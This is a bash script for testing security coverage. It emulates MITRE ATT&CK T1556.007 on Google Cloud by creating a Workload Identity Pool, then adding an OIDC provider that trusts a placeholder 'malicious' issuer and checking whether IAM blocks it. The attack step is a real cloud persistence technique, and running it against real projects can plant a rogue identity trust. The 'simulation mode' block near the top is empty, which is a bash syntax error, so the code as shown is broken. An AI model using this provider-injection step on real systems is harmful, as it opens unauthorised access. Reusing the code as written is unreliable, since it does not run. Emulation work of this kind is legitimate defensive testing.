#!/usr/bin/env bash
source "$(dirname "$0")/../common.sh"

# MITRE ATT&CK Mapping Script
# Technique: T1556.007 - Modify Authentication Process: Hybrid Identity
# Tactics: Credential Access, Defense Evasion, Persistence
# Platform: Google Cloud Platform (GCP)

PROJECT_ID="${PROJECT_SECURE:-mitre-secure}"
RANDOM_ID=$(LC_ALL=C tr -dc 'a-z0-9' < /dev/urandom | head -c 6)
POOL_ID="ttp-pool-${RANDOM_ID}"
PROVIDER_ID="ttp-provider-${RANDOM_ID}"
ISSUER_URL="https://malicious-identity-provider.com/${RANDOM_ID}"

# --- Mocking for Simulation Mode ---
if [ "$SIMULATE_GCP" = "true" ]; then
fi

echo "====================================================================="
echo "Simulating T1556.007: Modify Authentication Process (Hybrid Identity)"
echo "Target: Workload Identity Federation"
echo "====================================================================="

# --- 1. Setup ---
echo "[*] Phase 1: Setup - Creating temporary Workload Identity Pool..."
run_gcloud iam workload-identity-pools create "${POOL_ID}" \
    --location="global" \
    --display-name="MITRE TTP Simulation Pool" \
    --project "${PROJECT_ID}"
SETUP_STATUS=$?

if [ $SETUP_STATUS -ne 0 ]; then
    echo "[-] Setup FAILED: Could not create Workload Identity Pool."
    exit 1
fi

# --- 2. Execution ---
echo "[*] Phase 2: Execution - Adding a malicious Workload Identity Provider..."
# Adversaries may add an unauthorized provider to trust identities they control.
EXEC_OUTPUT=$(run_gcloud iam workload-identity-pools providers create-oidc "${PROVIDER_ID}" \
    --location="global" \
    --workload-identity-pool="${POOL_ID}" \
    --issuer-uri="${ISSUER_URL}" \
    --attribute-mapping="google.subject=assertion.sub" \
    --project "${PROJECT_ID}" 2>&1)
EXEC_STATUS=$?

# --- 3. Validation ---
echo "[*] Phase 3: Validation - Analyzing results..."
if [ "$SIMULATE_GCP" = "true" ]; then
    echo "[+] Validation: (Simulated) Malicious provider creation verified via mock audit logs."
elif [ $EXEC_STATUS -eq 0 ]; then
    # Check if the provider exists and is active
    PROVIDER_STATE=$(run_gcloud iam workload-identity-pools providers describe "${PROVIDER_ID}" \
        --location="global" \
        --workload-identity-pool="${POOL_ID}" \
        --project "${PROJECT_ID}" --format="value(state)" 2>/dev/null)
    
    if [ "$PROVIDER_STATE" = "ACTIVE" ]; then
        echo "[+] Validation: Provider ${PROVIDER_ID} is ACTIVE. TTP EXECUTED."
    else
        echo "[-] Validation FAILED: Provider created but state is not ACTIVE (State: ${PROVIDER_STATE})."
        exit 1
    fi
elif echo "$EXEC_OUTPUT" | grep -q "Permission denied" || echo "$EXEC_OUTPUT" | grep -q "Forbidden"; then
    echo "[+] Validation: PREVENTED. IAM permissions or Organization Policies blocked the action."
    echo "[+] This confirms 'Prevention' coverage for T1556.007."
else
    echo "[-] Validation FAILED: Unexpected error during execution."
    echo "$EXEC_OUTPUT"
    exit 1
fi

# --- 4. Teardown ---
echo "[*] Phase 4: Teardown - Cleaning up resources..."
# Providers must be deleted before the pool
run_gcloud iam workload-identity-pools providers delete "${PROVIDER_ID}" \
    --location="global" \
    --workload-identity-pool="${POOL_ID}" \
    --project "${PROJECT_ID}" --quiet > /dev/null 2>&1
echo "[+] Deleted Workload Identity Provider ${PROVIDER_ID}."

run_gcloud iam workload-identity-pools delete "${POOL_ID}" \
    --location="global" \
    --project "${PROJECT_ID}" --quiet > /dev/null 2>&1
echo "[+] Deleted Workload Identity Pool ${POOL_ID}."

echo "====================================================================="
echo "[+] T1556.007 Evaluation Complete."
echo "====================================================================="

# --- Coverage Mapping (Information Only) ---
echo "[*] Associated GCP Controls for T1556.007:"
echo "    - Prevention: IAM 'iam.workloadIdentityPools.create' and 'iam.workloadIdentityPoolProviders.create'"
echo "    - Detection: SCC ETD or Cloud Logging monitoring for Pool/Provider creation."
echo "    - Telemetry: Cloud Audit Log 'google.iam.v1.WorkloadIdentityPools.CreateWorkloadIdentityPoolProvider'"
